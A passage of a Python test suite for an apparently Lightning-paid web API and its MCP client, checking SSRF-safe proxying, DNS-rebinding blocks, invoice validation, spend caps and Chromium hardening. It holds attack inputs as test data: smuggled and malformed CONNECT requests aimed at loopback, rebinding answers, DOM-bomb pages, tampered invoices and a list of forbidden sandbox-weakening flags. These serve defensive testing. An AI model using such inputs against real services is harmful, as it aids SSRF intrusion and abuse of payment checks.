        "mcp registry",
        "free tier",
        "/v1/topup",
        "/favicon.ico",
    ):
        assert needle in lowered, needle

    readme = (root / "README.md").read_text(encoding="utf-8")
    assert "version-1.3.0" in readme and "CHANGELOG.md" in readme
    assert readme.index("CHANGELOG.md") < 1500
    assert "https://satsforge.tail55ceab.ts.net" in readme
    assert "GET /v1/topup" in readme and "/favicon.ico" in readme
    assert "TRUSTED_PROXY_HEADER" in readme and "TRUSTED_PROXY_HOPS" in readme
    for stale in ("trycloudflare", "http://localhost", "http://127.0.0.1"):
        assert stale not in readme, stale

    env_example = (root / ".env.example").read_text(encoding="utf-8")
    assert "PUBLIC_BASE_URL=https://satsforge.tail55ceab.ts.net" in env_example
    assert "L402_API_BASE_URL=https://satsforge.tail55ceab.ts.net" in env_example
    assert "TRUST_PROXY_HEADERS=false" in env_example
    assert "TRUSTED_PROXY_HEADER=X-Forwarded-For" in env_example
    assert "TRUSTED_PROXY_HOPS=1" in env_example
    for stale in ("trycloudflare", "http://localhost", "http://127.0.0.1", "[TEMPLATE]"):
        assert stale not in env_example, stale

    server = json.loads((root / "server.json").read_text(encoding="utf-8"))
    assert server["version"] == "1.3.0"
    assert server["websiteUrl"] == "https://satsforge.tail55ceab.ts.net/llms.txt"
    assert "https://satsforge.tail55ceab.ts.net" in server["websiteUrl"]

    compose = (root / "docker-compose.yml").read_text(encoding="utf-8")
    assert '127.0.0.1:8000:8000' in compose
    assert 'TRUST_PROXY_HEADERS: "true"' in compose
    assert "TRUSTED_PROXY_HEADER: ${TRUSTED_PROXY_HEADER:-X-Forwarded-For}" in compose
    assert "TRUSTED_PROXY_HOPS: ${TRUSTED_PROXY_HOPS:-1}" in compose
    compose_without_internal_healthcheck = "\n".join(
        line for line in compose.splitlines() if "urlopen(" not in line
    )
    assert "urlopen(" in compose  # renderer has an internal healthcheck
    for stale in ("trycloudflare", "http://localhost", "http://127.0.0.1"):
        assert stale not in compose_without_internal_healthcheck, stale


# ---------------------------------------------------------------------------
# v1.1.2 deep security hardening tests
# ---------------------------------------------------------------------------


async def test_l402_and_lightning_digest_checks_use_hmac_compare_digest(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    import inspect

    import app.state_store as state_store_module

    l402_src = inspect.getsource(l402_module)
    assert "hmac.compare_digest(calculated_hash, payment_hash)" in l402_src
    assert "hmac.compare_digest(backend_preimage, token.preimage)" in l402_src
    assert "calculated_hash != payment_hash" not in l402_src
    assert "backend_preimage != token.preimage" not in l402_src
    lightning_src = inspect.getsource(lightning_module)
    assert "payment_hash == self._payment_hash" not in lightning_src
    # The state store never compares payment hashes or preimage digests directly.
    state_src = inspect.getsource(state_store_module)
    assert "payment_hash ==" not in state_src and "preimage ==" not in state_src

    settings = make_settings(tmp_path)
    service = L402Service(settings, DemoBackend(TEST_PREIMAGE))
    spec = ENDPOINTS_BY_PATH["/v1/clean-markdown"]
    challenge = await service.create_challenge(spec)
    real_compare = l402_module.hmac.compare_digest
    calls: list[tuple[Any, Any]] = []

    def spy(a: Any, b: Any) -> bool:
        calls.append((a, b))
        return real_compare(a, b)

    monkeypatch.setattr(l402_module.hmac, "compare_digest", spy)
    calls.clear()
    parsed = service.parse_authorization(f"L402 {challenge.macaroon}:{TEST_PREIMAGE}")
    assert parsed.valid is True
    assert any(a == TEST_PAYMENT_HASH and b == TEST_PAYMENT_HASH for a, b in calls)

    before = len(calls)
    wrong = service.parse_authorization(f"L402 {challenge.macaroon}:{OTHER_PREIMAGE}")
    assert wrong.valid is False and wrong.reason == "invalid_preimage"
    assert len(calls) > before

    class MismatchBackend:
        provider_name = "mismatch"

        async def create_invoice(self, *, amount_sats: int, memo: str, expiry_seconds: int) -> Invoice:
            raise AssertionError("not used")

        async def get_payment_status(self, payment_hash: str) -> PaymentStatus:
            return PaymentStatus(paid=True, preimage=OTHER_PREIMAGE)

        async def close(self) -> None:
            return None

    mismatch_service = L402Service(settings, MismatchBackend())
    parsed_mismatch = mismatch_service.parse_authorization(f"L402 {challenge.macaroon}:{TEST_PREIMAGE}")
    assert parsed_mismatch.valid is True
    before = len(calls)
    check = await mismatch_service.check_settlement(parsed_mismatch)
    assert check.ok is False and check.reason == "invalid_preimage"
    assert len(calls) > before

    # DemoBackend hash lookup also uses constant-time comparison and rejects wrong hashes.
    demo = DemoBackend(TEST_PREIMAGE)
    before = len(calls)
    assert (await demo.get_payment_status(TEST_PAYMENT_HASH)).paid is True
    assert len(calls) > before
    assert (await demo.get_payment_status("0" * 64)).paid is False


async def test_connect_tunnel_is_rejected_for_port_80_and_all_non_443_targets() -> None:
    table: dict[str, list[str]] = {"public.test": ["93.184.216.34"]}
    proxy = SafeBrowserProxy(make_resolver({}, mutable=table), connect_timeout=1.0)
    port = await proxy.start()
    opened: list[tuple[str, int]] = []
    resolved: list[tuple[str, int]] = []
    original_resolve = proxy._resolve_public

    async def spy_resolve(host: str, upstream_port: int) -> str | None:
        resolved.append((host, upstream_port))
        return await original_resolve(host, upstream_port)

    proxy._resolve_public = spy_resolve  # type: ignore[method-assign]

    class RecordingWriter:
        def __init__(self) -> None:
            self.closed = False

        def write(self, chunk: bytes) -> None:
            return None

        async def drain(self) -> None:
            return None

        def close(self) -> None:
            self.closed = True

    async def fake_upstream(ip: str, upstream_port: int) -> tuple[asyncio.StreamReader, Any]:
        opened.append((ip, upstream_port))
        reader = asyncio.StreamReader()
        reader.feed_data(b"ok")
        reader.feed_eof()
        return reader, RecordingWriter()

    proxy._open_upstream = fake_upstream  # type: ignore[method-assign]

    async def exchange(payload: bytes) -> bytes:
        reader, writer = await asyncio.open_connection("127.0.0.1", port)
        try:
            writer.write(payload)
            await writer.drain()
            return await asyncio.wait_for(reader.read(), timeout=2.0)
        finally:
            writer.close()

    try:
        # Every port other than 443 is rejected with HTTP 403 before any upstream socket opens.
        forced_403 = (
            b"CONNECT public.test:80 HTTP/1.1\r\nHost: public.test:80\r\n\r\n",
            b"CONNECT public.test:8080 HTTP/1.1\r\nHost: public.test:8080\r\n\r\n",
            b"CONNECT public.test:0443 HTTP/1.1\r\n\r\n",
            b"CONNECT public.test:4430 HTTP/1.1\r\n\r\n",
            b"CONNECT public.test:22 HTTP/1.1\r\n\r\n",
            b"CONNECT public.test:443:443 HTTP/1.1\r\n\r\n",
            b"CONNECT ::1:443 HTTP/1.1\r\n\r\n",
            "CONNECT public.test\u200b:443 HTTP/1.1\r\n\r\n".encode("utf-8"),
            b"connect public.test:80 HTTP/1.1\r\n\r\n",
            b"CoNnEcT public.test:80 HTTP/1.1\r\n\r\n",
            b"CONNECT  public.test:80 HTTP/1.1\r\n\r\n",
            b"CONNECT public.test:80  HTTP/1.1\r\n\r\n",
            b"CONNECT public.test\t:443 HTTP/1.1\r\n\r\n",
            b"CONNECT public.test:443@127.0.0.1 HTTP/1.1\r\n\r\n",
            b"CONNECT [::1]:80 HTTP/1.1\r\n\r\n",
            b"CONNECT [::1]:8080 HTTP/1.1\r\n\r\n",
        )
        for payload in forced_403:
            data = await exchange(payload)
            assert b" 403 " in data[:24], (payload, data[:80])
            assert opened == [], payload

        # Loopback IPv6 on 443 is rejected after SSRF validation and never opens a socket.
        data = await exchange(b"CONNECT [::1]:443 HTTP/1.1\r\nHost: [::1]:443\r\n\r\n")
        assert b" 403 " in data[:24] and opened == []
        # Port-80/8080 targets must never even reach DNS resolution.
        assert ("public.test", 80) not in resolved
        assert ("public.test", 8080) not in resolved
        for target in (
            "public.test:80",
            "public.test:8080",
            "[::1]:80",
            "public.test:0443",
            "public.test",
            "public.test:443\n",
            "public.test:\t443",
            "public.test:443:443",
            "::1:443",
            "public.test\u200b:443",
        ):
            assert SafeBrowserProxy._parse_connect_host(target) is None, target
        assert SafeBrowserProxy._parse_connect_host("public.test:443") == ("public.test", 443)

        # The one allowed tunnel type still works: CONNECT host:443.
        expected_head = b"HTTP/1.1 200 Connection Established\r\n\r\n"
        reader, writer = await asyncio.open_connection("127.0.0.1", port)
        try:
            writer.write(b"CONNECT public.test:443 HTTP/1.1\r\nHost: public.test:443\r\n\r\n")
            await writer.drain()
            response = await asyncio.wait_for(reader.readexactly(len(expected_head) + 2), timeout=2.0)
        finally:
            writer.close()
        assert response == expected_head + b"ok"
        assert opened == [("93.184.216.34", 443)]
    finally:
        await proxy.close()


async def test_pinned_network_backend_blocks_dns_rebinding_on_next_connection() -> None:
    inner_calls: list[tuple[str, int]] = []

    class FakeInnerBackend:
        async def connect_tcp(
            self, host: str, port: int, timeout: float | None = None,
            local_address: str | None = None, socket_options: Any = None,
        ) -> str:
            inner_calls.append((host, port))
            return "stream"

        async def connect_unix_socket(self, path: str, timeout: float | None = None, socket_options: Any = None) -> str:
            return "unix"

        async def sleep(self, seconds: float) -> None:
            return None

    answers = [["93.184.216.34"], ["10.0.0.5"]]
    resolver = SafeResolver(resolve_fn=lambda host, port: answers.pop(0))
    backend = PinnedNetworkBackend(resolver, inner=FakeInnerBackend())  # type: ignore[arg-type]
    assert await backend.connect_tcp("rebind.test", 443) == "stream"
    with pytest.raises(SSRFBlockedError):
        await backend.connect_tcp("rebind.test", 443)
    # The second connection was freshly validated and rejected; the old public socket is never reused.
    assert inner_calls == [("93.184.216.34", 443)]


async def test_safe_fetcher_disables_keepalive_and_revalidates_dns_per_request() -> None:
    class FakePoolResponse:
        status = 200
        headers = [(b"content-type", b"text/html; charset=utf-8")]

        async def aiter_stream(self) -> Any:
            yield b"<html><body>ok</body></html>"

    class FakePoolContext:
        async def __aenter__(self) -> FakePoolResponse:
            return FakePoolResponse()

        async def __aexit__(self, *args: Any) -> bool:
            return False

    class FakePool:
        def __init__(self) -> None:
            self.calls: list[dict[str, Any]] = []
            self.closed = False

        def stream(self, method: str, url: str, **kwargs: Any) -> FakePoolContext:
            self.calls.append({"method": method, "url": url, **kwargs})
            return FakePoolContext()

        async def aclose(self) -> None:
            self.closed = True

    probe = SafeFetcher()
    try:
        assert probe._pool._max_keepalive_connections == 0
    finally:
        await probe.close()

    table: dict[str, list[str]] = {"public.test": ["93.184.216.34"]}
    resolve_calls: list[tuple[str, int]] = []

    def resolver_fn(host: str, port: int) -> list[str]:
        resolve_calls.append((host, port))
        return table[host]

    fetcher = SafeFetcher(resolver=SafeResolver(resolve_fn=resolver_fn))
    original_pool = fetcher._pool
    await original_pool.aclose()
    fake_pool = FakePool()
    fetcher._pool = fake_pool  # type: ignore[assignment]
    try:
        page = await fetcher.fetch("https://public.test/page")
        assert page.status_code == 200
        assert len(fake_pool.calls) == 1
        first_headers = fake_pool.calls[0]["headers"]
        assert first_headers["Connection"] == "close"
        assert ("public.test", 443) in resolve_calls

        resolve_count = len(resolve_calls)
        raw = await fetcher.request_json(
            "POST",
            "https://public.test/api",
            headers={"Connection": "keep-alive", "X-Test": "1"},
            payload={"a": 1},
        )
        assert raw.status == 200
        assert len(fake_pool.calls) == 2
        second_headers = fake_pool.calls[1]["headers"]
        assert second_headers["Connection"] == "close"
        assert second_headers["X-Test"] == "1"
        assert len(resolve_calls) > resolve_count

        # DNS rebinding after the validated request: every new request re-resolves and fails closed.
        table["public.test"] = ["127.0.0.1"]
        calls_before = len(fake_pool.calls)
        with pytest.raises(SSRFBlockedError):
            await fetcher.fetch("https://public.test/page")
        with pytest.raises(SSRFBlockedError):
            await fetcher.request_json("GET", "https://public.test/api")
        assert len(fake_pool.calls) == calls_before
    finally:
        await fetcher.close()


async def test_bolt11_amount_decoder_parses_multipliers_and_rejects_bad_invoices() -> None:
    valid = {
        INVOICE_ZERO: 0,
        make_bolt11("", prefix="lntb"): 0,
        make_bolt11("", prefix="lnbcrt"): 0,
        make_bolt11("", prefix="LNBC".lower()): 0,
        make_bolt11("150n"): 15,
        make_bolt11("150n").upper(): 15,
        make_bolt11("150000p"): 15,
        make_bolt11("10000p"): 1,
        make_bolt11("10n"): 1,
        make_bolt11("1u"): 100,
        make_bolt11("50u"): 5_000,
        make_bolt11("1m"): 100_000,
        make_bolt11("500n", prefix="lnbcrt"): 50,
        make_bolt11("25u", prefix="lntb"): 2_500,
        make_bolt11("1"): 100_000_000,
    }
    for invoice, expected in valid.items():
        assert mcp_server.decode_bolt11_amount_sats(invoice) == expected, invoice
        assert mcp_server.parse_bolt11_amount_sats(invoice) == expected, invoice
        assert decode_bolt11_amount_sats(invoice) == expected, invoice
        hrp, payload = verify_bech32(invoice)
        assert hrp.startswith(("lnbc", "lntb"))
        assert len(payload) >= 7

    # Unchecksummed lookalikes and legacy fake invoices must be rejected.
    for legacy in (
        "lnbc1qqqq",
        "lnbc150n1realinvoice",
        "LNBC150N1REALINVOICE",
        "lnbc150000p1x",
        "lnbc11x",
    ):
        with pytest.raises(ValueError):
            mcp_server.decode_bolt11_amount_sats(legacy)

    # A single changed character breaks the BIP-0173 Bech32 checksum.
    good = make_bolt11("150n")
    tampered_index = good.rfind("1") + 10
    tampered_char = "q" if good[tampered_index] != "q" else "p"
    tampered = good[:tampered_index] + tampered_char + good[tampered_index + 1 :]
    with pytest.raises(ValueError, match="checksum"):
        mcp_server.decode_bolt11_amount_sats(tampered)

    malformed = (
        "",
        "notaninvoice",
        "lnbc",
        make_bolt11("150n")[:-1],
        make_bolt11("150n") + "q",
        encode_bolt11("lnbc0150n", [((i * 7 + 3) % 32) for i in range(40)]),
        encode_bolt11("lnbc00n", [((i * 7 + 3) % 32) for i in range(40)]),
        make_bolt11("15p"),
        make_bolt11("1p"),
        make_bolt11("15n") + " ",
        " " + make_bolt11("15n"),
        make_bolt11("15n") + "\n",
        make_bolt11("150n", prefix="bc"),
        "lnbc15p1x",
        "lnbc50n1!!!",
        "lnbc50n1abc_def",
        "lnbc50n1abc/def",
        "lnbc50n1abc=def",
        f"lnbc{'9' * 21}n1x",
    )
    for invoice in malformed:
        with pytest.raises(ValueError):
            mcp_server.decode_bolt11_amount_sats(invoice)

    # Mixed-case invoices are rejected; uppercase a character known to be a letter.
    lowercase_invoice = make_bolt11("150n")
    letter_index = next(
        index for index in range(lowercase_invoice.rfind("1") + 1, len(lowercase_invoice)) if lowercase_invoice[index].isalpha()
    )
    mixed_case = (
        lowercase_invoice[:letter_index]
        + lowercase_invoice[letter_index].upper()
        + lowercase_invoice[letter_index + 1 :]
    )
    with pytest.raises(ValueError, match="mixes upper-case and lower-case"):
        mcp_server.decode_bolt11_amount_sats(mixed_case)


def _mcp_real_transport(invoice: str, price_sats: int) -> tuple[httpx.MockTransport, list[httpx.Request]]:
    requests: list[httpx.Request] = []

    def handler(request: httpx.Request) -> httpx.Response:
        requests.append(request)
        if "authorization" in request.headers:
            return httpx.Response(200, json={"ok": True})
        return httpx.Response(
            402,
            json={
                "error": "payment_required",
                "reason": "free_tier_exhausted",
                "macaroon": "MACAROON",
                "invoice": invoice,
                "price_sats": price_sats,
                "demo_mode": False,
            },
            headers={"WWW-Authenticate": f'L402 macaroon="MACAROON", invoice="{invoice}"'},
        )

    return httpx.MockTransport(handler), requests


async def test_mcp_rejects_zero_fractional_malformed_and_bait_and_switch_invoices_before_payment() -> None:
    paid: list[str] = []

    async def payer(invoice: str) -> str:
        paid.append(invoice)
        return TEST_PREIMAGE

    def client_for(invoice: str, price_sats: int, *, path_price: int | None = None, max_price: int = 100, max_session: int = 500) -> tuple[mcp_server.L402Client, list[httpx.Request]]:
        transport, requests = _mcp_real_transport(invoice, price_sats)
        client = mcp_server.L402Client(
            base_url="https://api.example.test",
            transport=transport,
            demo_preimage="",
            nwc_url="",
            max_price_sats=max_price,
            max_session_sats=max_session,
            invoice_payer=payer,
        )
        return client, requests

    payload = {"url": "https://example.com/page"}

    # Zero-amount invoice: price 5 but invoice has no amount at all.
    zero_client, _ = client_for(INVOICE_ZERO, 5)
    with pytest.raises(mcp_server.PaymentRequiredError) as exc:
        await zero_client.post_paid("/v1/extract-metadata", payload)
    assert "zero amount" in str(exc.value)

    # Sub-satoshi fractional pico and nano invoices.
    for bad in (INVOICE_FRACTIONAL, make_bolt11("15n")):
        bad_client, _ = client_for(bad, 5)
        with pytest.raises(mcp_server.PaymentRequiredError) as exc:
            await bad_client.post_paid("/v1/extract-metadata", payload)
        assert "fractional" in str(exc.value) or "below one satoshi" in str(exc.value)

    # Malformed invoice string.
    malformed_client, _ = client_for("not-a-bolt11-invoice", 5)
    with pytest.raises(mcp_server.PaymentRequiredError) as exc:
        await malformed_client.post_paid("/v1/extract-metadata", payload)
    assert "invalid BOLT-11 invoice amount" in str(exc.value)

    # Bait-and-switch: JSON says 5 sats but the invoice charges 50,000 sats.
    higher_client, _ = client_for(INVOICE_50000, 5)
    with pytest.raises(mcp_server.PaymentRequiredError) as exc:
        await higher_client.post_paid("/v1/extract-metadata", payload)
    assert "does not match" in str(exc.value) and "50000" in str(exc.value)

    # Lower invoice than the advertised endpoint price.
    lower_client, _ = client_for(INVOICE_14, 15)
    with pytest.raises(mcp_server.PaymentRequiredError) as exc:
        await lower_client.post_paid("/v1/dns-ssl-audit", {"domain": "example.com"})
    assert "does not match" in str(exc.value) and "14 sats" in str(exc.value)

    # JSON and invoice agree on 15 sats for a 20-sat endpoint: the catalog price wins.
    catalog_client, _ = client_for(INVOICE_15, 15)
    with pytest.raises(mcp_server.PaymentRequiredError) as exc:
        await catalog_client.post_paid("/v1/web-search", {"query": "test"})
    assert "endpoint price" in str(exc.value) and "20 sats" in str(exc.value)

    # Query strings and dot segments cannot bypass the endpoint catalog price check.
    query_client, _ = client_for(INVOICE_10, 10)  # 10 sats, matches advertised but not extract-metadata's 5
    with pytest.raises(mcp_server.PaymentRequiredError) as exc:
        await query_client.post_paid("/v1/extract-metadata?debug=1", payload)
    assert "endpoint price" in str(exc.value) and "5 sats" in str(exc.value)
    traversal_client, _ = client_for(INVOICE_15, 15)  # 15 sats, matches advertised but web-search is 20
    with pytest.raises(mcp_server.PaymentRequiredError) as exc:
        await traversal_client.post_paid("/v1/extract-metadata/../web-search", {"query": "test"})
    assert "endpoint price" in str(exc.value) and "20 sats" in str(exc.value)

    # Per-call cap is checked against the decoded invoice amount.
    capped_client, _ = client_for(INVOICE_5, 5, max_price=4)
    with pytest.raises(mcp_server.PaymentRequiredError) as exc:
        await capped_client.post_paid("/v1/extract-metadata", payload)
    assert "above L402_MCP_MAX_PRICE_SATS=4" in str(exc.value)

    assert paid == []

    # A valid invoice that matches the catalog and 402 body is paid exactly once.
    good_client, requests = client_for(INVOICE_5, 5)
    assert await good_client.post_paid("/v1/extract-metadata", payload) == {"ok": True}
    assert paid == [INVOICE_5]
    assert good_client.session_spent_sats == 5
    assert requests[-1].headers["authorization"] == f"L402 MACAROON:{TEST_PREIMAGE}"


async def test_mcp_nwc_is_never_called_for_invalid_or_oversized_invoices(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    nwc_calls: list[str] = []

    async def fake_nwc(url: str, invoice: str) -> str:
        nwc_calls.append(invoice)
        return TEST_PREIMAGE

    monkeypatch.setattr(mcp_server, "pay_invoice_nwc", fake_nwc)

    def make_nwc_client(invoice: str, price_sats: int, **kwargs: Any) -> mcp_server.L402Client:
        transport, _ = _mcp_real_transport(invoice, price_sats)
        return mcp_server.L402Client(
            base_url="https://api.example.test",
            transport=transport,
            demo_preimage="",
            nwc_url="nostr+walletconnect://dummy",
            max_price_sats=kwargs.get("max_price", 100),
            max_session_sats=kwargs.get("max_session", 500),
        )

    for invoice, price, path, payload in (
        (INVOICE_ZERO, 5, "/v1/extract-metadata", {"url": "https://example.com"}),
        (INVOICE_FRACTIONAL, 5, "/v1/extract-metadata", {"url": "https://example.com"}),
        (INVOICE_50000, 5, "/v1/extract-metadata", {"url": "https://example.com"}),
        (INVOICE_5, 5, "/v1/extract-metadata", {"url": "https://example.com"}),
    ):
        kwargs = {"max_price": 4} if invoice == INVOICE_5 else {}
        client = make_nwc_client(invoice, price, **kwargs)
        with pytest.raises(mcp_server.PaymentRequiredError):
            await client.post_paid(path, payload)
    assert nwc_calls == []

    good = make_nwc_client(INVOICE_5, 5)
    assert await good.post_paid("/v1/extract-metadata", {"url": "https://example.com"}) == {"ok": True}
    assert nwc_calls == [INVOICE_5]
    assert good.session_spent_sats == 5


async def test_mcp_session_spend_cap_blocks_looped_and_concurrent_calls() -> None:
    paid: list[str] = []

    async def payer(invoice: str) -> str:
        paid.append(invoice)
        return TEST_PREIMAGE

    transport, _ = _mcp_real_transport(INVOICE_15, 15)
    client = mcp_server.L402Client(
        base_url="https://api.example.test",
        transport=transport,
        demo_preimage="",
        nwc_url="",
        max_price_sats=100,
        max_session_sats=30,
        invoice_payer=payer,
    )
    payload = {"domain": "example.com"}
    assert await client.post_paid("/v1/dns-ssl-audit", payload) == {"ok": True}
    assert await client.post_paid("/v1/dns-ssl-audit", payload) == {"ok": True}
    assert client.session_spent_sats == 30
    with pytest.raises(mcp_server.PaymentRequiredError) as exc:
        await client.post_paid("/v1/dns-ssl-audit", payload)
    message = str(exc.value)
    assert "session_spend_cap_exceeded" in message
    assert "spent_sats=30" in message and "L402_MCP_MAX_SESSION_SATS=30" in message
    assert len(paid) == 2
    assert client.session_spent_sats == 30

    # Spend persistence spans restarts; reset explicitly before checking a fresh client cap.
    mcp_server.reset_mcp_session_spend()

    # Concurrent calls reserve their amount atomically; only one 15-sat call fits under a 15-sat cap.
    entered = asyncio.Event()
    release = asyncio.Event()
    concurrent_paid: list[str] = []

    async def slow_payer(invoice: str) -> str:
        concurrent_paid.append(invoice)
        entered.set()
        await release.wait()
        return TEST_PREIMAGE

    transport2, _ = _mcp_real_transport(INVOICE_15, 15)
    concurrent = mcp_server.L402Client(
        base_url="https://api.example.test",
        transport=transport2,
        demo_preimage="",
        nwc_url="",
        max_price_sats=100,
        max_session_sats=15,
        invoice_payer=slow_payer,
    )
    first_task = asyncio.create_task(concurrent.post_paid("/v1/dns-ssl-audit", payload))
    await asyncio.wait_for(entered.wait(), timeout=2.0)
    with pytest.raises(mcp_server.PaymentRequiredError) as exc:
        await concurrent.post_paid("/v1/dns-ssl-audit", payload)
    assert "session_spend_cap_exceeded" in str(exc.value)
    release.set()
    assert await first_task == {"ok": True}
    assert len(concurrent_paid) == 1
    assert concurrent.session_spent_sats == 15
    assert concurrent.session_tracker.reserved_sats == 0

    # The session cap is enforced before wallet selection, with a clear cap error even without a wallet.
    mcp_server.reset_mcp_session_spend()
    transport_nowallet, _ = _mcp_real_transport(INVOICE_5, 5)
    nowallet = mcp_server.L402Client(
        base_url="https://api.example.test",
        transport=transport_nowallet,
        demo_preimage="",
        nwc_url="",
        max_price_sats=100,
        max_session_sats=0,
    )
    with pytest.raises(mcp_server.PaymentRequiredError) as exc:
        await nowallet.post_paid("/v1/extract-metadata", {"url": "https://example.com/page"})
    assert "session_spend_cap_exceeded" in str(exc.value)
    assert nowallet.session_tracker.reserved_sats == 0

    # A failed wallet attempt is uncertain: it keeps its reservation and block.
    mcp_server.reset_mcp_session_spend()

    async def failing_payer(invoice: str) -> str:
        raise RuntimeError("wallet offline")

    transport3, _ = _mcp_real_transport(INVOICE_15, 15)
    tracker = mcp_server.SessionSpendTracker()
    failing = mcp_server.L402Client(
        base_url="https://api.example.test",
        transport=transport3,
        demo_preimage="",
        nwc_url="",
        max_price_sats=100,
        max_session_sats=15,
        session_tracker=tracker,
        invoice_payer=failing_payer,
    )
    with pytest.raises(mcp_server.PaymentRequiredError):
        await failing.post_paid("/v1/dns-ssl-audit", payload)
    assert tracker.spent_sats == 0 and tracker.reserved_sats == 15
    assert mcp_server._active_payment_block() is not None
    mcp_server.reset_payment_block()


async def test_mcp_session_cap_config_defaults_and_validation(monkeypatch: pytest.MonkeyPatch) -> None:
    def make(monkeypatch_obj: pytest.MonkeyPatch | None = None) -> mcp_server.L402Client:
        return mcp_server.L402Client(
            base_url="https://api.example.test",
            transport=httpx.MockTransport(lambda request: httpx.Response(200, json={})),
            demo_preimage="",
            nwc_url="",
        )

    assert make().max_session_sats == 500
    monkeypatch.setenv("L402_MCP_MAX_SESSION_SATS", "25")
    assert make().max_session_sats == 25
    monkeypatch.setenv("L402_MCP_MAX_SESSION_SATS", "0")
    assert make().max_session_sats == 0
    monkeypatch.setenv("L402_MCP_MAX_SESSION_SATS", "-5")
    assert make().max_session_sats == 0
    monkeypatch.setenv("L402_MCP_MAX_SESSION_SATS", "not-a-number")
    assert make().max_session_sats == 500
    monkeypatch.delenv("L402_MCP_MAX_SESSION_SATS", raising=False)
    assert mcp_server.L402Client(base_url="https://api.example.test", max_session_sats=-10).max_session_sats == 0
    assert mcp_server.DEFAULT_MAX_SESSION_SATS == 500
    mcp_server.reset_mcp_session_spend()
    assert mcp_server._SESSION_TRACKER.spent_sats == 0

    # The tool helper uses the process-wide session tracker so separate tool calls share the cap.
    import inspect

    source = inspect.getsource(mcp_server._session_client)
    assert "L402Client(session_tracker=_SESSION_TRACKER)" in source


async def test_chromium_zero_leak_flags_are_present_on_every_launch(tmp_path: Path) -> None:
    required_flags = {
        "--host-resolver-rules=MAP * ~NOTFOUND , EXCLUDE 127.0.0.1",
        "--disable-quic",
        "--disable-dns-prefetch",
        "--dns-prefetch-disable",
        "--webrtc-ip-handling-policy=disable_non_proxied_udp",
        "--force-webrtc-ip-handling-policy=disable_non_proxied_udp",
        "--js-flags=--max-old-space-size=256",
        "--disable-background-networking",
        "--disable-component-update",
        "--no-pings",
    }
    table = {"public.test": ["93.184.216.34"]}
    harness = FakePlaywrightHarness({"html": JS_RENDERED_HTML})
    renderer = PlaywrightRenderer(
        make_settings(tmp_path, render_max_uses=1, render_max_concurrency=1),
        make_resolver({}, mutable=table),
        playwright_factory=harness.factory,
    )
    try:
        await renderer.render("https://public.test/one")
        await renderer.render("https://public.test/two")  # triggers recycle + second launch
        args = renderer._browser_args()
        assert required_flags <= set(args)
        assert "--force-webrtc-ip-handling-policy" not in args
        # Returning a copy prevents callers from mutating the hardened flag tuple.
        args.clear()
        assert required_flags <= set(renderer._browser_args())
    finally:
        await renderer.close()

    assert len(harness.launch_history) == 2
    for launch in harness.launch_history:
        assert launch["chromium_sandbox"] is True
        launch_args = launch["args"]
        assert required_flags <= set(launch_args)
        joined = " ".join(launch_args)
        for forbidden in ("--no-sandbox", "--single-process", "--disable-web-security", "--proxy-server"):
            assert forbidden not in joined, forbidden
        assert all("--proxy-server" not in arg for arg in launch_args)


async def test_renderer_aborts_dom_bombs_before_page_content_and_closes_context(tmp_path: Path) -> None:
    table = {"public.test": ["93.184.216.34"]}
    limit = 65_536
    expected_js = "document.documentElement ? document.documentElement.outerHTML.length : 0"
    bomb_configs = (
        {"html": "<html><body>" + "A" * 200_000 + "</body></html>"},
        {"html": JS_RENDERED_HTML, "dom_size": 500_000},
        {
            "html": '<html><body><svg><image href="data:image/png;base64,' + "A" * 100_000 + '"/></svg></body></html>'
        },
    )
    for config in bomb_configs:
        harness = FakePlaywrightHarness(config)
        renderer = PlaywrightRenderer(
            make_settings(tmp_path, render_max_html_bytes=limit),
            make_resolver({}, mutable=table),
            playwright_factory=harness.factory,
        )
        try:
            with pytest.raises(UpstreamTooLargeError) as exc_info:
                await renderer.render("https://public.test/app")
            assert str(limit) in exc_info.value.message
            assert harness.evaluate_calls == 0
            assert harness.evaluated_expressions == []
            assert len(harness.isolated_expressions) == 1
            assert "outerHTML" in harness.isolated_expressions[0]
            assert harness.cdp_detached == 1
            methods = [method for method, _params in harness.cdp_commands]
            assert methods == ["Page.getFrameTree", "Page.createIsolatedWorld", "Runtime.evaluate"]
            assert harness.content_calls == 0
            assert len(harness.contexts) == 1 and harness.contexts[0].closed is True
            assert harness.closed_context is True
            assert harness.closed_browser is False  # the warm browser survives for the next request
        finally:
            await renderer.close()

    # Exactly at the limit is allowed and proceeds to page.content().
    boundary = FakePlaywrightHarness({"html": JS_RENDERED_HTML, "dom_size": limit})
    boundary_renderer = PlaywrightRenderer(
        make_settings(tmp_path, render_max_html_bytes=limit),
        make_resolver({}, mutable=table),
        playwright_factory=boundary.factory,
    )
    try:
        page = await boundary_renderer.render("https://public.test/app")
        assert page.status_code == 200
        assert boundary.evaluate_calls == 0 and boundary.content_calls == 1
        assert boundary.closed_context is True
    finally:
        await boundary_renderer.close()

    # Evaluation failure or an invalid size fails closed without serializing the DOM.
    for config in (
        {"evaluate_error": RuntimeError("page crashed")},
        {"dom_size": -1},
        {"dom_size": "not-a-number"},
        {"dom_size": float("nan")},
    ):
        harness = FakePlaywrightHarness(config)
        renderer = PlaywrightRenderer(
            make_settings(tmp_path, render_max_html_bytes=limit),
            make_resolver({}, mutable=table),
            playwright_factory=harness.factory,
        )
        try:
            with pytest.raises(RenderError):
                await renderer.render("https://public.test/app")
            assert harness.content_calls == 0
            assert harness.closed_context is True
        finally:
            await renderer.close()


def test_dom_bomb_abort_preserves_fair_billing(tmp_path: Path) -> None:
    table = {"public.test": ["93.184.216.34"]}
    dom_bomb = [True]
    limit = 65_536
    payload = {"url": "https://public.test/app", "selectors": {"title": "h1"}}

    def setup(settings_dir: Path, *, free_calls: int = 1) -> tuple[Any, FakePlaywrightHarness]:
        def dom_size(*_args: Any) -> int:
            return 500_000 if dom_bomb[0] else len(JS_RENDERED_HTML)

        settings = make_settings(
            settings_dir,
            free_calls_per_window=free_calls,
            render_max_html_bytes=limit,
        )
        harness = FakePlaywrightHarness({"html": JS_RENDERED_HTML, "dom_size": dom_size})
        renderer = PlaywrightRenderer(
            settings,
            make_resolver({}, mutable=table),
            playwright_factory=harness.factory,
        )
        return make_app(settings, fetcher=FakeFetcher(), auditor=FakeAuditor(), renderer=renderer), harness

    # Render is always paid: a DOM-bomb abort leaves the token unspent and never calls page.content().
    app, harness = setup(tmp_path / "free")
    with TestClient(app) as client:
        challenge = request_challenge(client, "/v1/render-extract", payload)
        dom_bomb[0] = True
